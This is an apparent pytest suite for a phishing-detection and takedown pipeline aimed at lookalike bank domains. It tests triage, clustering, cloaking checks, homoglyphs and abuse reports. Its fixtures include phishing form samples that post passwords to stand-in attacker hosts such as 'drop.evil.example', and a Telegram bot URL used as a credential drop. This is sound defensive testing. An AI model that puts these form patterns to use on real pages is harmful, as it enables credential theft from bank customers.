"""P1–P8 (docs/superpowers/specs/2026-12-24-problems-and-fixes.md). Eq. 2 is unchanged: these tests also check that no
new signal or path confirms on its own."""
import ipaddress
from datetime import datetime, timezone
from pathlib import Path

import fakeredis.aioredis
import pytest

from evidence.bundle import build_bundle
from evidence.report import render_abuse_report
from services.config import SETTINGS
from services.decoy.scanners import is_scanner
from services.enrich.confirm import Signal, analyze_page, cloaking_diff, decide, drop_key
from services.enrich.deception import Links, evaluate
from services.enrich.enrichers import Enrichment
from services.enrich.fetch import FetchedPage, Unreachable
from services.enrich.fingerprint import dom_structure_hash
from services.enrich.platform import platform_resource
from services.graph.build import drop_edges, edges_for, name_template
from services.graph.cluster import cluster
from services.graph.snapshot import TAKEDOWN_ROUTE
from services.ingest.brands import load_brands
from services.ingest.triage import cert_triage, triage
from services.monitor.baseline import compare, snapshot

BRANDS = load_brands(SETTINGS.brands_file).brands
ICICI = next(b for b in BRANDS if b.name.startswith("ICICI"))
ICICI_HOME = f"https://{ICICI.legit_domains[0]}"
KEY = "11" * 32


def page(html, url="https://icici-verify-kyc.top/login", via="httpx", status=200):
    return FetchedPage(url=url, final_url=url, status=status, html=html, headers={}, redirect_chain=[],
                       screenshot=None, favicon=None, scripts=[], via=via)


def _edges(*enrichments):
    ids: dict[tuple, int] = {}
    return [(d, ids.setdefault((k, v), len(ids) + 100), w)
            for d, e in enumerate(enrichments, 1) for k, v, w in edges_for(e)]


# ---- P1 shared infrastructure --------------------------------------------------------------------------------------
def test_two_unrelated_sites_on_one_shared_hosting_ip_never_cluster():
    a = Enrichment(ip_addresses=["160.153.0.10"], asn=26496, dom_hash="kit-one")   # GoDaddy shared hosting
    b = Enrichment(ip_addresses=["160.153.0.10"], asn=26496, dom_hash="kit-two")
    assert not {k for d in (a, b) for k, *_ in edges_for(d)} & {"ip", "asn"}
    assert cluster(_edges(a, b)) == []


# ---- P2 platform-hosted sites --------------------------------------------------------------------------------------
@pytest.mark.parametrize("host,want", [
    ("sbi-kyc.netlify.app", ("netlify", "sbi-kyc")),
    ("a.b.icici-login.vercel.app", ("vercel", "icici-login")),
    ("hdfc-verify.web.app", ("firebase", "hdfc-verify")),
    ("my.bucket.s3.ap-south-1.amazonaws.com", ("aws-s3", "my.bucket")),
    ("netlify.app", None), ("example.com", None),
])
def test_platform_resource_from_host(host, want):
    assert platform_resource(host) == want


def test_platform_resource_from_path_style_url():
    assert platform_resource("storage.googleapis.com", "https://storage.googleapis.com/sbi-kyc/index.html") \
        == ("gcs", "sbi-kyc")


def test_brand_on_a_platform_is_a_candidate_with_the_resource_named():
    t = triage("sbi-kyc-verify.netlify.app")
    assert t.is_candidate and ("platform_hosted", "netlify:sbi-kyc-verify") in {(r.feature, r.value) for r in t.reasons}
    assert not triage("mysite.netlify.app").is_candidate


def test_platform_site_gives_a_resource_level_target_and_report(tmp_path):
    e = Enrichment(ip_addresses=["3.33.0.1"], asn=16509, nameservers=["dns1.p01.nsone.net"],
                   registrar="Name.com, Inc.", platform="netlify", platform_resource="sbi-kyc")
    kinds = {k: v for k, v, _ in edges_for(e)}
    assert kinds.get("platform_resource") == "netlify:sbi-kyc" and "platform_resource" in TAKEDOWN_ROUTE
    assert not {"ip", "registrar", "nameserver"} & set(kinds)  # nothing that would take down the platform itself
    b = build_bundle(tmp_path, "b1", {"dom.html": b"<html></html>"}, KEY)
    body = render_abuse_report(domain="sbi-kyc.netlify.app", recipient="abuse@name.com", bundle=b, signals=[],
                               enrichment={"registrar": "Name.com, Inc."}, campaign_label=None,
                               generated_at=datetime.now(timezone.utc),
                               platform={"platform": "netlify", "resource_id": "sbi-kyc",
                                         "abuse_route": "https://www.netlify.com/abuse/"})
    assert "Resource id: `sbi-kyc`" in body and "https://www.netlify.com/abuse/" in body
    assert "abuse@name.com" not in body and "not takedown targets" in body


# ---- P3 reverse proxies ----------------------------------------------------------------------------------------------
def test_several_brand_names_on_one_certificate_raise_each_score():
    names = ["icici-secure-login.top", "hdfc-secure-login.top", "cdn.example.org"]
    single = {n: triage(n).score for n in names}
    got = {n: t for n, t in zip(names, cert_triage(names))}
    for n in names[:2]:
        assert got[n].score == pytest.approx(min(1.0, single[n] + 0.15))
        assert "multi_brand_cert" in {r.feature for r in got[n].reasons}
    assert got["cdn.example.org"].score == single["cdn.example.org"]
    one = cert_triage(["icici-secure-login.top", "www.icici-secure-login.top"])  # one registrable domain: no boost
    assert all("multi_brand_cert" not in {r.feature for r in t.reasons} for t in one)


@pytest.mark.parametrize("target,want", [
    ("https://api.telegram.org/bot123456789:AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA/sendMessage", "telegram-bot:123456789"),
    ("https://evil.example/post.php?x=1", "evil.example/post.php"),
    ("https://formspree.io/f/xyzabcd", "formspree.io/f/xyzabcd"),
    ("https://formspree.io/", None), ("https://api.sendgrid.com/v3/mail/send", None),
])
def test_drop_key(target, want):
    assert drop_key(target) == want


def test_shared_drop_destination_clusters_two_sites():
    sig = [Signal("credential_post_foreign_origin", "strong", "", ("endpoint:evil.example",), drop="evil.example/p.php")]
    edges = [(d, 500, w) for d in (1, 2) for _, _, w in drop_edges(sig)]
    assert [c.domain_ids for c in cluster(edges)] == [{1, 2}]


def test_name_template():
    assert name_template("icici-kyc-2291.top", ICICI.tokens) == "{b}-kyc-#"


RELAY = (f'<html><head><title>Login</title><link rel="stylesheet" href="{ICICI_HOME}/assets/site.css">'
         f'<script src="{ICICI_HOME}/js/app.js"></script></head><body>'
         + "".join(f"<div><p>section {i}</p><span>x</span></div>" for i in range(12))
         + '<form method="post" action="/session"><input name="u"><input type="password" name="p"></form>'
         '</body></html>')


def test_live_relay_is_one_strong_signal_and_never_confirms_alone():
    r = analyze_page(page(RELAY), "icici-verify-kyc.top", ICICI, {}, {}, None, None)
    relay = [s for s in r.signals if s.name == "live_relay"]
    assert len(relay) == 1 and relay[0].strength == "strong" and r.verdict != "confirmed"


def test_live_relay_plus_known_kit_confirms():
    r = analyze_page(page(RELAY), "icici-verify-kyc.top", ICICI, {dom_structure_hash(RELAY): "kit-r"}, {}, None, None)
    assert r.verdict == "confirmed"


def test_live_relay_and_foreign_post_to_the_same_endpoint_are_one_piece_of_evidence():
    html = RELAY.replace('action="/session"', 'action="https://drop.evil.example/s"')
    r = analyze_page(page(html), "icici-verify-kyc.top", ICICI, {}, {}, None, None)
    assert {"live_relay", "credential_post_foreign_origin"} <= {s.name for s in r.signals}
    assert r.verdict != "confirmed" and r.strong_count == 1


# ---- P4 hacked legitimate sites ----------------------------------------------------------------------------------
def test_legitimate_page_with_an_external_form_goes_to_human_review_not_a_verdict():
    url = f"{ICICI_HOME}/login"
    clean = snapshot('<form action="/auth"><input type="password"></form>', url)
    hacked = snapshot('<form action="/auth"><input type="password"></form>'
                      '<form action="https://collect.evil.example/x"><input type="password"></form>', url)
    legit = {d for d in ICICI.legit_domains}
    alerts = compare(clean, hacked, url + "?session=abc", legit)
    assert {a.kind for a in alerts} == {"new_login_form", "form_action_foreign"}
    assert all(a.url == url for a in alerts)  # the page, without the query; never the whole domain
    assert compare(None, clean, url, legit) == []  # the site's own login form is its normal state
    # the monitor never reaches the verdict path
    src = "".join(p.read_text(encoding="utf-8") for p in Path("services/monitor").glob("*.py"))
    assert "decide(" not in src and "domain_verdicts" not in src and "org_domains" not in src


# ---- P5 short-lived sites ---------------------------------------------------------------------------------------
async def test_high_priority_candidates_are_fetched_first():
    from services.api.workers.enrich_worker import QUEUE, QUEUE_HI, pop_next
    r = fakeredis.aioredis.FakeRedis(decode_responses=True)
    await r.lpush(QUEUE, "1", "2")
    await r.lpush(QUEUE_HI, "9")
    assert [await pop_next(r, 1) for _ in range(3)] == ["9", "2", "1"]


# ---- P6 cloaking -------------------------------------------------------------------------------------------------
def test_cloaking_diff():
    clean = page("<html><title>Welcome</title></html>")
    phish = page('<html><title>Welcome</title><input type="password"></html>')
    assert cloaking_diff(clean, page(clean.html)) == {}
    assert cloaking_diff(clean, phish) == {"password_form": (False, True)}
    assert cloaking_diff(page(clean.html, via="playwright"), phish) == {}  # rendered vs raw: content not compared
    assert cloaking_diff(Unreachable("x"), clean) == {"reachable": (False, True)}


def test_cloaking_plus_one_strong_never_confirms():
    sigs = [Signal("cloaking", "moderate", ""), Signal("kit_dom_hash_match", "strong", "", ("dom:a",))]
    assert decide(sigs)[0] == "candidate"


# ---- P7 homoglyphs -----------------------------------------------------------------------------------------------
CYR = {"a": "а", "e": "е", "o": "о", "p": "р", "c": "с"}


@pytest.mark.parametrize("brand", BRANDS, ids=lambda b: b.name)
def test_cyrillic_variants_of_every_brand_are_candidates(brand):
    for tok in (t for t in brand.tokens if len(t) >= 4 and any(ch in CYR for ch in t)):
        i = next(i for i, ch in enumerate(tok) if ch in CYR)
        name = f"{tok[:i]}{CYR[tok[i]]}{tok[i + 1:]}-login.top"
        t = triage(name)
        assert t.is_candidate and t.brand == brand.name, name
        assert any(r.feature == "normalized" for r in t.reasons), name


# ---- P8 scanners -------------------------------------------------------------------------------------------------
def test_scanner_lists():
    assert is_scanner("162.142.125.7", None) and is_scanner("8.8.8.8", "Mozilla/5.0 zgrab/0.x")
    assert not is_scanner("8.8.8.8", "Mozilla/5.0") and not is_scanner("not-an-ip", None)


def test_a_scanner_probe_from_the_domains_own_ip_is_not_evidence():
    ip = "162.142.125.7"
    ev = [{"id": 1, "kind": "probe", "source_ip": ip, "user_agent": "Mozilla/5.0", "path": "/.env.bak"}]
    sigs, arts = evaluate(ev, Links("x.top", frozenset({ip})), window_s=0)
    assert [s.name for s in sigs] == ["scanner_traffic"] and sigs[0].strength == "weak" and not arts
    assert ipaddress.ip_address(ip)


# ---- review fixes (Froggy) ---------------------------------------------------------------------------------------
def test_a_registered_domain_redirecting_to_a_platform_is_not_a_platform_resource():
    assert platform_resource("sbi-kyc.xyz", "https://benign.netlify.app/") is None
    assert platform_resource("s3.amazonaws.com", "https://evil.example/x") is None  # a redirect, not the bucket


def test_a_hotlinked_brand_icon_or_logo_is_not_a_live_relay():
    html = (f'<html><head><link rel="icon" href="{ICICI_HOME}/favicon.ico"></head><body>'
            f'<img src="{ICICI_HOME}/logo.png"><form action="/s"><input type="password"></form></body></html>')
    assert "live_relay" not in {s.name for s in analyze_page(page(html), "x.top", ICICI, {}, {}, None, None).signals}


def test_drop_edges_come_from_strong_signals_and_shared_relays_give_no_key():
    weak = Signal("credential_post_foreign_origin_js", "moderate", "", ("endpoint:eppo.cloud",), drop="eppo.cloud/x")
    assert drop_edges([weak]) == []
    assert drop_key("https://smtpjs.com/v3/smtpjs.aspx") is None
    assert drop_key("https://api.web3forms.com/submit") is None


async def test_a_rate_limited_host_gets_no_request_at_all(monkeypatch):
    from services.enrich import confirm as c
    calls = []

    async def fetch(domain, **kw):
        calls.append(kw)
        return Unreachable("x")

    async def enrich(domain, page):
        return Enrichment()

    async def limiter(host):
        return False
    monkeypatch.setattr(c, "fetch", fetch)
    monkeypatch.setattr(c, "enrich", enrich)
    res, pg, _ = await c.confirm("x.top", None, known_kits={}, brand_favicons={}, issuer=None, limiter=limiter)
    assert res.signals[0].name == "rate_limited" and pg is None and calls == []


def test_ascii_lookalike_records_the_normalized_name():
    t = triage("icic1-login.top")
    from services.ingest.homoglyph import skeleton
    assert t.is_candidate and ("normalized", skeleton("icic1-login.top")) in {(r.feature, r.value) for r in t.reasons}
    assert not any(r.feature == "normalized" for r in triage("sbi-login.top").reasons)  # plain name: nothing to fold
